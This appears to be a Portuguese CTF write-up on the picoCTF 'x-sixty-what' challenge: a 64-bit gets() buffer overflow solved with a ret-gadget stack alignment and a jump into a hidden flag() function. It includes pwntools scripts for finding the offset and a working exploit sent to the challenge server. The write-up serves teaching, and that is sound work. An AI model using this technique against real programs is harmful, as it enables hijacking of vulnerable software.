# Write-up: x-sixty-what

*Buffer overflow em binário 64 bits — picoCTF Academy (via Cylab Academy)*

## Introdução

O desafio "x-sixty-what" é um binário de 64 bits com um buffer overflow clássico. O objetivo é usar esse overflow pra forçar o programa a chamar uma função escondida chamada `flag()`, que lê e imprime o conteúdo de um arquivo `flag.txt`.

## 1. Primeira olhada no binário (Ghidra)

O primeiro passo foi jogar o binário no Ghidra e deixar ele descompilar o código. Apareceram três funções importantes:

```c
undefined8 main(void)
{
  __gid_t __rgid;
  setvbuf(stdout,(char *)0x0,2,0);
  __rgid = getegid();
  setresgid(__rgid,__rgid,__rgid);
  puts("Welcome to 64-bit. Give me a string that gets you the flag: ");
  vuln();
  return 0;
}

void vuln(void)
{
  char local_48 [64];
  gets(local_48);
  return;
}

void flag(void)
{
  char local_58 [72];
  FILE *local_10;
  local_10 = fopen("flag.txt","r");
  if (local_10 == (FILE *)0x0) {
    printf("%s %s","Please create 'flag.txt' in this directory with your","own debugging flag.\n");
    exit(0);
  }
  fgets(local_58,0x40,local_10);
  printf(local_58);
  return;
}
```

Repare em três coisas:

- `vuln()` usa `gets()` para ler para um buffer de 64 bytes. O problema é que `gets()` nunca verifica o tamanho do que está sendo digitado, então dá pra estourar esse buffer de propósito.
- `flag()` existe dentro do binário, mas ninguém a chama. Se eu conseguir fazer o programa "pular" pra lá, ela abre o `flag.txt` e imprime o conteúdo.
- `main()` nunca chama `flag()` — então o salto precisa ser forçado manipulando a pilha (stack) através do overflow.

## 2. O problema de simplesmente pular pro endereço certo

Em binários de 32 bits, normalmente basta sobrescrever o endereço de retorno com o endereço da função desejada e pronto. Só que em 64 bits isso sozinho não é garantido: existe uma regra da convenção de chamadas (ABI) dizendo que, no momento em que uma instrução `call` acontece, o ponteiro de pilha (`rsp`) precisa estar alinhado em um múltiplo de 16 bytes.

Quando se faz um buffer overflow e se pula direto pra dentro de uma função através do endereço de retorno, a pilha fica "desarrumada" — o `rsp` pode não cair nesse múltiplo de 16 que algumas instruções exigem (por exemplo, instruções que usam registradores SSE, comuns em funções como `printf` e `fopen`). Se o alinhamento estiver errado, o programa trava com um erro de segmentação.

```
 rsp alinhado (múltiplo de 16)        rsp desalinhado
 +------------------------+           +------------------------+
 | 0x7ffdb000              |           | 0x7ffdb008              |
 +------------------------+           +------------------------+
     -> tudo funciona                     -> instruções com SSE travam
```

Ou seja: só achar o endereço certo pra pular não basta em 64 bits — é preciso também consertar esse alinhamento antes de chegar lá.

## 3. Encontrando os endereços com o GDB

Usando o GDB, encontrei dois endereços:

1. O endereço da função `flag`, usando `disas flag` e pegando o primeiro endereço listado: `0x0000000000401236`.
2. O endereço de uma instrução `ret` solta dentro de `main`: `0x0000000000401350`. Uma instrução `ret` simplesmente devolve a execução pro ponto em que a pilha "parou" antes.

A ideia é usar esse `ret` como uma espécie de "almofada": ele consome 8 bytes da pilha sem fazer mais nada além disso, o que é justamente o suficiente pra corrigir o alinhamento de 16 bytes antes do salto de verdade pra `flag()`.

```
payload:  [ buffer/lixo ] -> [ endereço do RET ] -> [ endereço de FLAG+5 ]
                                    |                         |
                                    v                         v
                          consome 8 bytes da pilha     pula pra dentro de
                          (ajusta o alinhamento)         flag() já alinhado
```

## 4. Medindo o offset exato

Pra saber exatamente quantos bytes mandar antes de alcançar o endereço de retorno, usei este script com pwntools:

```python
from pwn import *

# Gera um padrão cíclico de 200 bytes, em blocos de 8 em 8
padrao = cyclic(200, n=8)

p = process('./vuln(2)')
p.sendline(padrao)
p.wait()  # espera o programa travar

core = p.corefile  # guarda o estado da memória (core dump) no momento do crash
offset = cyclic_find(core.read(core.rsp, 8), n=8)
print(f"O offset exato é: {offset}")
```

Resumindo como funciona:

- `cyclic(200, n=8)` cria uma sequência em que cada grupo de 8 bytes é único — assim dá pra identificar exatamente "onde" dentro da sequência o programa travou.
- Quando o programa trava, o core dump guarda uma foto da memória naquele instante, incluindo o valor que estava no registrador `rsp` (o ponteiro de pilha).
- `core.read(core.rsp, 8)` lê os 8 bytes que estavam exatamente onde o `rsp` apontava no momento da falha.
- `cyclic_find(...)` procura esses 8 bytes dentro do padrão original e diz em que posição (offset) eles estavam.

O resultado foi **72**. Ou seja: os primeiros 72 bytes enviados caem dentro do buffer e do "lixo" da pilha, e a partir do byte 73 já começa o endereço de retorno.

## 5. Montando e enviando o exploit final

Com o endereço do `ret` (`0x401350`), o endereço da `flag()` (`0x401236`) e o offset (`72`), montei o payload final e mandei pro servidor do desafio:

```python
from pwn import *

p = remote('chatelaine.cylabacademy.net', 13583)

payload = b'A' * 72 + p64(0x401350) + p64(0x40123b)

p.sendline(payload)
print(p.recvall().decode())
```

Dois detalhes importantes nesse payload:

- Em vez de `0x401236` (o começo exato da função `flag`), usei `0x40123b` — **5 bytes depois** do início da função. Pular pro endereço exato deu erro (pelo problema de alinhamento explicado acima), e pular 8 bytes ou mais pra frente também deu erro, provavelmente por pular instruções do início da função que são necessárias pra ela funcionar corretamente (como a reserva de espaço na pilha para as variáveis locais).
- `p64(...)` converte o endereço para 8 bytes no formato que um processador de 64 bits espera (little-endian).

Rodando esse script contra o servidor remoto, a flag foi impressa na tela.

## Resumo visual do ataque

```
   buffer (72 bytes de "A")
   +--------------------------------------+
   |  AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA |
   +--------------------------------------+
   |  endereço do RET (0x401350)           |  <- "almofada" de 8 bytes,
   +--------------------------------------+     ajusta o alinhamento
   |  endereço de FLAG+5 (0x40123b)        |  <- pula de fato pra dentro
   +--------------------------------------+     da função flag()
```

## Conclusão

Esse desafio juntou duas ideias centrais:

1. Um buffer overflow clássico, causado por `gets()` não limitar o tamanho da entrada.
2. Um cuidado extra que a arquitetura 64 bits exige: garantir que a pilha esteja alinhada em 16 bytes antes de pular pra dentro de outra função, usando uma instrução `ret` solta como "enchimento" pra corrigir esse alinhamento.
